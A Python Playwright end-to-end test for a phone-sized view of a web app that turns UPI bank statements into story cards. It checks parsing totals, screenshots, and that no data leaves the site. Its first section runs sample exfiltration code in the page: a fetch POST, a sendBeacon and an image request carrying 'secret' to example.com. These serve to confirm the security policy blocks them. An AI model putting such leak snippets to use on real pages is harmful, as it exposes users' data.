"""End-to-end check of the built site in a phone-sized Chromium.

Usage: python3 test/e2e.py http://localhost:4173/ test/fixtures shots/
"""
import sys
from pathlib import Path
from playwright.sync_api import sync_playwright

BASE, FIX, SHOTS = sys.argv[1], Path(sys.argv[2]), Path(sys.argv[3])
SHOTS.mkdir(parents=True, exist_ok=True)
EXPECT_PAYMENTS, EXPECT_SPENT = 292, 48539

results = []


def check(name, ok, detail=""):
    results.append((name, ok, detail))
    print(("PASS " if ok else "FAIL ") + name + (f"  ({detail})" if detail else ""))


with sync_playwright() as p:
    browser = p.chromium.launch()
    ctx = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    page = ctx.new_page()
    errors, requests_after_load = [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("console", lambda m: m.type == "error" and errors.append(m.text))

    page.goto(BASE + "#upi")
    page.wait_for_load_state("networkidle")
    page.screenshot(path=str(SHOTS / "00-home.png"))
    page.on("request", lambda r: requests_after_load.append(r.url))

    # 1) The page cannot send data anywhere.
    blocked = page.evaluate("""async () => {
        try { await fetch('https://example.com/x', {method:'POST', body:'secret'}); return false; }
        catch (e) { return true; }
    }""")
    check("fetch to another site is blocked", blocked)
    beacon = page.evaluate("""() => new Promise((res) => {
        const seen = new Set();
        document.addEventListener('securitypolicyviolation', (e) => seen.add(e.blockedURI));
        try { navigator.sendBeacon('https://example.com/b', 'x'); } catch (e) { seen.add('beacon-threw'); }
        const img = new Image(); img.src = 'https://example.com/leak.gif?d=secret';
        setTimeout(() => res([...seen].join(' ')), 800);
    })""")
    check("sendBeacon is blocked by the security policy", "example.com/b" in beacon or "beacon-threw" in beacon, beacon)
    check("image leak to another site is blocked", "leak.gif" in beacon, beacon)
    errors.clear()

    # 2) Each statement layout parses to the right totals.
    for f in ["bank-a.csv", "bank-b.xlsx", "bank-c.pdf", "app-d-locked.pdf"]:
        page.goto("about:blank")
        page.goto(BASE + "#upi")
        page.set_input_files("#file", str(FIX / f))
        if "locked" in f:
            page.wait_for_selector(".sheet input", timeout=20000)
            page.fill(".sheet input", "wrong-pass")
            page.click(".sheet button[type=submit]")
            page.wait_for_selector(".hint-wrong", timeout=20000)
            check(f"{f}: wrong password is caught", True)
            page.fill(".sheet input", "kunal1234")
            page.click(".sheet button[type=submit]")
        page.wait_for_selector(".card.active", timeout=30000)
        pays = int(page.get_attribute('.card[data-i="0"] [data-count]', "data-count"))
        spent = int(page.get_attribute('.card[data-i="1"] [data-count]', "data-count"))
        ids = page.eval_on_selector_all(".card", "els => els.length")
        check(f"{f}: payments", pays == EXPECT_PAYMENTS, f"got {pays}")
        check(f"{f}: spent", abs(spent - EXPECT_SPENT) <= 1, f"got {spent}")
        top = page.text_content('.card .big.name')
        check(f"{f}: top merchant", top.strip() == "Raghu Tea Stall", f"got {top!r}, {ids} cards")

    # 3) Sample story: walk every card and screenshot it.
    page.goto("about:blank")
    page.goto(BASE + "#upi")
    page.click("#sample")
    page.wait_for_selector(".card.active")
    n = page.eval_on_selector_all(".card", "els => els.length")
    for i in range(n):
        page.wait_for_timeout(1300)
        page.screenshot(path=str(SHOTS / f"{i + 1:02d}-card.png"))
        if i < n - 1:
            page.mouse.click(330, 500)
    page.wait_for_function("document.querySelector('.share-preview')?.src?.startsWith('blob:')", timeout=10000)
    page.wait_for_timeout(500)
    page.screenshot(path=str(SHOTS / f"{n:02d}-card.png"))
    # Save the share image itself
    with page.expect_download() as dl:
        page.click('[data-act="save"]')
    dl.value.save_as(str(SHOTS / "share-card.png"))
    check("share image downloads", (SHOTS / "share-card.png").stat().st_size > 50000)

    # 4) Back navigation
    page.mouse.click(40, 500)
    page.wait_for_timeout(300)
    active = page.get_attribute(".card.active", "data-i")
    check("tap left goes back", active == str(n - 2), f"active={active}")

    # Allowed: the page-view pixel (fixed URL, no data). The leak test above is checked separately.
    outside = [u for u in requests_after_load if not u.startswith((BASE, "blob:", "data:", "https://kunalranjan.goatcounter.com/count?p=/insights-wrapped", "https://example.com/leak.gif"))]
    check("no requests left the site during use", not outside, ", ".join(outside[:5]))
    real_errors = [e for e in errors if "Content Security Policy" not in e and "ERR_TUNNEL" not in e]
    check("no page errors", not real_errors, " | ".join(real_errors[:3]))
    browser.close()

failed = [r for r in results if not r[1]]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
